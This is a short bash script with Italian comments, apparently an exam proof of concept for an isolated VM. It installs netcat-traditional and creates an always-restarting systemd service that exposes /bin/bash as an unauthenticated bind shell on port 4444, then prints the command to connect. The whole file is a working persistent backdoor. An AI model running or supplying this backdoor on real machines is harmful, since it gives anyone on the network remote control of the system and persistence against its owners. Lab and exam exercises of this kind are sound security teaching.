#!/bin/bash
# Es: unit systemd che espone una shell /bin/bash in rete via netcat (listen).
# PoC d'esame su VM isolata: e' una backdoor, usala solo sulla macchina fornita.
set -euo pipefail
PORT="${1:-4444}"

# netcat-openbsd (default Debian) non ha -e: serve la versione traditional.
sudo apt-get update -qq
sudo apt-get install -y netcat-traditional

sudo tee /etc/systemd/system/netcat-shell.service >/dev/null <<EOF
[Unit]
Description=Netcat bind shell (PoC esame)
After=network.target

[Service]
ExecStart=/bin/nc.traditional -l -p ${PORT} -e /bin/bash
Restart=always

[Install]
WantedBy=multi-user.target
EOF

sudo systemctl daemon-reload
sudo systemctl enable --now netcat-shell.service

# ponytail: nc.traditional serve 1 connessione poi esce; Restart=always la ri-arma.
IP=$(hostname -I | awk '{print $1}')
echo "[+] Shell in ascolto su ${IP}:${PORT}"
echo "[+] Dalla tua macchina:  nc ${IP} ${PORT}"
